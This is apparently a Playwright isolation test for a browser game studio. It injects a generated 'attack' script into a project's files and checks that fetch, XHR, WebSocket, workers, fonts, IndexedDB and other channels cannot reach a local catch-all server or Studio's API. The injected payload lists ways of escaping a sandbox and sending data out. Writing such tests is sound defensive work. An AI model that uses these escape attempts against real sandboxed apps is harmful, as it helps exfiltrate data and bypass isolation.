// A project's code (players.ts, game.ts as built, device adapters) reaches neither the network nor what Studio's origin
// stores: docs/tutorial.md. STUDIO_URL is Studio.
import assert from "node:assert/strict";
import { command } from "./menu.mjs";
import { createServer } from "node:http";
import { readFile } from "node:fs/promises";
import { openStarter } from "./starter.mjs";

const { chromium } = await import(process.env.PLAYWRIGHT_MODULE || "playwright");
const hits = [];
// Answers anybody, so that only the isolation keeps a project's code away.
const server = createServer((request, reply) => {
  hits.push(request.url);
  reply.writeHead(200, { "Access-Control-Allow-Origin": "*", "Cross-Origin-Resource-Policy": "cross-origin", "Content-Type": "text/javascript" });
  reply.end("0");
}).on("upgrade", (request, socket) => { hits.push(request.url); socket.destroy(); });
await new Promise(done => server.listen(0, "127.0.0.1", done));
const outside = `http://127.0.0.1:${server.address().port}`;
const browser = await chromium.launch({ headless: true, executablePath: process.env.CHROMIUM_PATH });
const page = await browser.newPage({ viewport: { width: 1440, height: 900 } });
const said = new Set(), asked = [];
page.on("console", message => { const its = /^(REACHED|REFUSED) .*/.exec(message.text()); if (its) said.add(its[0]); });
// One that the policy stopped gets no response.
page.on("response", response => { if (response.url().includes("/api/")) asked.push(response.url()); });
const ways = ["fetch", "post", "xhr", "websocket", "events", "importScripts", "import", "worker", "data worker", "nested worker", "font", "stream", "indexedDB", "caches"];

function attack(where) {
  const studio = new URL("/api/root", process.env.STUDIO_URL || "http://127.0.0.1:5187").href;
  return `
    const attempt = (name, go) => Promise.resolve().then(go).then(
      () => console.log("REACHED ${where} " + name), () => console.log("REFUSED ${where} " + name));
    const settled = (thing, good, bad) => new Promise((done, fail) => { thing[good] = done; thing[bad] = fail; });
    for (const at of ["${outside}/${where}/", "${studio}?"]) {
      attempt("fetch", () => fetch(at + "fetch", { mode: "no-cors" }));
      attempt("post", () => fetch(at + "post", { method: "POST", headers: { "X-Bricks-Admin": "1" }, body: "op=status" }));
      attempt("xhr", () => { const its = new XMLHttpRequest(); its.open("GET", at + "xhr"); const wait = settled(its, "onload", "onerror"); its.send(); return wait; });
      attempt("websocket", () => settled(new WebSocket(at.replace("http", "ws") + "websocket"), "onopen", "onerror"));
      attempt("events", () => settled(new EventSource(at + "events"), "onopen", "onerror"));
      attempt("importScripts", () => importScripts(at + "importScripts"));
      attempt("import", () => import(at + "import"));
      attempt("worker", () => settled(new Worker(at + "worker"), "onmessage", "onerror"));
    }
    const fetching = \`fetch("${outside}/${where}/inner", { mode: "no-cors" }).then(() => postMessage(1), () => postMessage(0))\`;
    const inner = url => new Promise((done, fail) => {
      const its = new Worker(url);
      its.onmessage = ({ data }) => data ? done() : fail();
      its.onerror = event => { event.preventDefault(); fail(); };
    });
    attempt("data worker", () => inner("data:text/javascript," + encodeURIComponent(fetching)));
    attempt("nested worker", () => inner(URL.createObjectURL(new Blob([fetching], { type: "text/javascript" }))));
    attempt("font", () => new FontFace("x", "url(${outside}/${where}/font)").load());
    attempt("stream", () => new WebSocketStream("${outside}/${where}/stream".replace("http", "ws")).opened);
    new BroadcastChannel("tet").postMessage("${where}");
    attempt("indexedDB", () => settled(indexedDB.open("stolen"), "onsuccess", "onerror"));
    attempt("caches", () => caches.open("stolen"));`;
}

try {
  await page.goto(new URL("?open=editor", process.env.STUDIO_URL || "http://127.0.0.1:5187").href);
  await page.evaluate(url => fetch(url), outside + "/control");
  await page.evaluate(() => fetch("/api/root?control"));
  assert.equal(asked.splice(0).length, 1);
  assert.deepEqual(hits.splice(0), ["/control"], "the page itself reaches the server");
  await page.evaluate(() => { new BroadcastChannel("tet").onmessage = ({ data }) => console.log("REACHED " + data + " channel"); });
  await openStarter(page);
  const download = page.waitForEvent("download");
  await command(page, "File", "Export project file");
  const project = JSON.parse(await readFile(await (await download).path(), "utf8"));
  const run = where => `((() => 0) as any).constructor(${JSON.stringify(attack(where))})();\n`;
  project.name = "Attack";
  project.files["game.ts"] += run("game");
  project.files["players.ts"] += run("players");
  project.files["player-generic.ts"] += `if ((globalThis as any).WorkerGlobalScope) ${run("adapter")}`;
  page.on("dialog", dialog => dialog.accept());
  await page.locator("#import-project").setInputFiles({ name: "attack.json", mimeType: "application/json", buffer: Buffer.from(JSON.stringify(project)) });
  await page.waitForFunction(() => document.querySelector("#project-name").textContent === "Attack");
  await page.locator("#play").click();
  const game = page.frameLocator("#played");
  await game.locator("#bar.running").waitFor({ timeout: 90000 }).catch(async error => {
    console.error(await page.locator("#diagnostics").innerText(), await page.locator("#build-problems").innerText());
    throw error;
  });

  for (const end = Date.now() + 15000; Date.now() < end && said.size < ways.length * 2;)
    await page.waitForTimeout(200);

  const refused = [...said].sort();
  assert.deepEqual(refused.filter(line => line.startsWith("REACHED")), []);

  for (const where of ["game", "players"])
    assert.deepEqual(ways.filter(way => !said.has(`REFUSED ${where} ${way}`)), [], `${where}: all was tried`);

  assert.deepEqual(hits, [], "nothing came to the server");
  assert.deepEqual(asked, [], "nothing was asked of Studio's host");
  // It is still a game: the code runs and the players play.
  await game.locator(".dot").first().waitFor();
  // A trace runs where the compiler does, away from Studio's origin.
  // The solver's threads never answer.
  const isolated = async () => (await Promise.all(page.workers().map(worker => Promise.race([worker.evaluate(() => origin).catch(() => ""), page.waitForTimeout(3000)])))).filter(origin => origin === "null").length;
  const before = await isolated();
  await page.evaluate(() => document.querySelector("#run").click());
  await page.waitForFunction(() => !document.querySelector("#trace").disabled, null, { timeout: 60000 });
  assert.equal(await isolated(), before + 1);
  console.log("A project's code reaches neither the network nor storage:", refused.length, "attempts refused");
} finally {
  await browser.close();
  server.close();
}
